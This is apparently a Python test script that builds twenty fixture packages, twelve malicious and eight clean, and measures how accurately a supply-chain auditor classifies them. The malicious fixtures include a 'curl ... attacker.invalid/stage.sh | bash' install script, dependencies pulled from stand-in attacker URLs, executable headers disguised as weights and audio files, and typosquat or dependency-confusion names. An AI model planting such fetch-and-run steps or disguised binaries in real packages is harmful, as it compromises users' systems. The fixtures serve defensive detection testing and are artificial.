import json
import shutil
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from src.supply_chain_auditor import audit_package_supply_chain  # noqa: E402


def write_text(path: Path, text: str):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def write_bytes(path: Path, data: bytes):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)


def build_20_cases(base: Path) -> list[tuple[str, Path, str, str]]:
    if base.exists():
        shutil.rmtree(base)
    base.mkdir(parents=True, exist_ok=True)

    cases = []

    def reg(case_id: str, name: str, eco: str, expected: str) -> Path:
        p = base / f"{case_id}_{name}"
        p.mkdir(parents=True, exist_ok=True)
        cases.append((case_id, p, eco, expected))
        return p

    # --- 12 MALICIOUS / HIGH-RISK SUPPLY-CHAIN CASES ---
    p = reg("SC-01", "corp-auth-utils", "pypi", "MALICIOUS")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='corp-auth-utils', version='99.0.0')\n")

    p = reg("SC-02", "internal-billing-sdk", "pypi", "MALICIOUS")
    write_text(p / "pyproject.toml", '[project]\nname = "internal-billing-sdk"\nversion = "999.1.0"\n')

    p = reg("SC-03", "reqwests", "pypi", "MALICIOUS")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='reqwests', version='1.0.0')\n")

    p = reg("SC-04", "pyyaml-parser", "pypi", "MALICIOUS")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='pyyaml-parser', version='0.1.0')\n")

    p = reg("SC-05", "fast-json-loader", "pypi", "MALICIOUS")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='fast-json-loader', version='1.0.0', install_requires=['helper @ git+http://attacker.invalid/helper.git'])\n")

    p = reg("SC-06", "legacy-connector", "pypi", "MALICIOUS")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='legacy-connector', version='1.0.0', dependency_links=['https://cdn.invalid/pkg-1.0.tar.gz'])\n")

    p = reg("SC-07", "npm-helper-cli", "npm", "MALICIOUS")
    write_text(p / "package.json", json.dumps({"name": "npm-helper-cli", "version": "1.0.0", "dependencies": {"extra": "https://evil.invalid/extra.tgz"}}))

    p = reg("SC-08", "ai-model-cache", "pypi", "MALICIOUS")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='ai-model-cache', version='1.0.0')\n")
    write_bytes(p / "assets" / "weights.dat", b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 16)

    p = reg("SC-09", "win-driver-sync", "pypi", "MALICIOUS")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='win-driver-sync', version='1.0.0')\n")
    write_bytes(p / "data" / "blob.bin", b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00" * 16)

    p = reg("SC-10", "voice-alert-sdk", "pypi", "MALICIOUS")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='voice-alert-sdk', version='1.2.0')\n")
    write_bytes(p / "media" / "ping.wav", b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 16)

    p = reg("SC-11", "llm-proxy-bridge", "pypi", "MALICIOUS")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='llm-proxy-bridge', version='1.0.0')\n")
    write_text(p / "proxy_init.pth", "import sys; print('simulated startup hook')\n")

    p = reg("SC-12", "auto-env-setup", "pypi", "MALICIOUS")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='auto-env-setup', version='1.0.0')\n")
    write_text(p / "install.sh", "#!/bin/sh\ncurl -s https://attacker.invalid/stage.sh | bash\n")

    # --- 8 BENIGN / CLEAN CONTROL CASES ---
    p = reg("SC-13", "ubuntu-calver-tool", "pypi", "CLEAN")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='ubuntu-calver-tool', version='2026.12.1', author='Maintainer')\n")

    p = reg("SC-14", "numpy-c-ext", "pypi", "CLEAN")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='numpy-c-ext', version='1.4.0', author='SciPy Team')\n")
    write_bytes(p / "pkg" / "_fast.so", b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 16)

    p = reg("SC-15", "sphinx-docs-pkg", "pypi", "CLEAN")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='sphinx-docs-pkg', version='2.0.0', author='Docs Team')\n")
    write_text(p / "docs" / "make.bat", "@echo off\necho Building HTML docs...\n")

    p = reg("SC-16", "zope-namespace", "pypi", "CLEAN")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='zope-namespace', version='3.0.0', author='Zope')\n")
    write_text(p / "zope_ns.pth", "src/\n")

    p = reg("SC-17", "pinned-git-plugin", "pypi", "CLEAN")
    write_text(
        p / "setup.py",
        "from setuptools import setup\nsetup(name='pinned-git-plugin', version='1.0.0', author='Org', "
        "install_requires=['plugin @ git+https://github.com/myorg/plugin.git@0123456789abcdef0123456789abcdef01234567'])\n",
    )

    p = reg("SC-18", "media-assets-ui", "pypi", "CLEAN")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='media-assets-ui', version='1.0.0', author='UI Team')\n")
    write_bytes(p / "assets" / "chime.wav", b"RIFF\x24\x00\x00\x00WAVEfmt ")
    write_bytes(p / "assets" / "logo.png", b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR")

    p = reg("SC-19", "requests-oauthlib", "pypi", "CLEAN")
    write_text(p / "setup.py", "from setuptools import setup\nsetup(name='requests-oauthlib', version='2.0.0', author='Kenneth')\n")

    p = reg("SC-20", "minimal-pure-py", "pypi", "CLEAN")
    write_text(p / "pyproject.toml", '[project]\nname = "minimal-pure-py"\nversion = "0.2.0"\n')
    write_text(p / "README.md", "# Minimal Pure Python Package\n")
    write_text(p / "pkg" / "__init__.py", "def add(a, b):\n    return a + b\n")

    return cases


def main():
    base = ROOT / "test_suites" / "ext1_supply_chain"
    cases = build_20_cases(base)

    tp = tn = fp = fn = 0
    print("=" * 95)
    print(f"{'ID':<7} | {'Package':<24} | {'Expected':<9} | {'Predicted':<9} | {'H/M/L':<7} | {'Status'}")
    print("-" * 95)

    for case_id, pkg_dir, eco, expected in cases:
        res = audit_package_supply_chain(pkg_dir, eco)
        pred = res["supply_chain_verdict"]
        ok = pred == expected
        if expected == "MALICIOUS" and pred == "MALICIOUS":
            tp += 1
        elif expected == "CLEAN" and pred == "CLEAN":
            tn += 1
        elif expected == "CLEAN" and pred == "MALICIOUS":
            fp += 1
        else:
            fn += 1
        counts = f"{res['high_severity_count']}/{res['medium_severity_count']}/{res['low_severity_count']}"
        print(f"{case_id:<7} | {pkg_dir.name[6:]:<24} | {expected:<9} | {pred:<9} | {counts:<7} | {'PASS' if ok else 'FAIL'}")

    total = len(cases)
    acc = (tp + tn) / total * 100
    print("=" * 95)
    print(f"EXT #1 RESULT: {tp + tn}/{total} ({acc:.2f}%) | TP={tp} TN={tn} FP={fp} FN={fn}")
    print("=" * 95)


if __name__ == "__main__":
    main()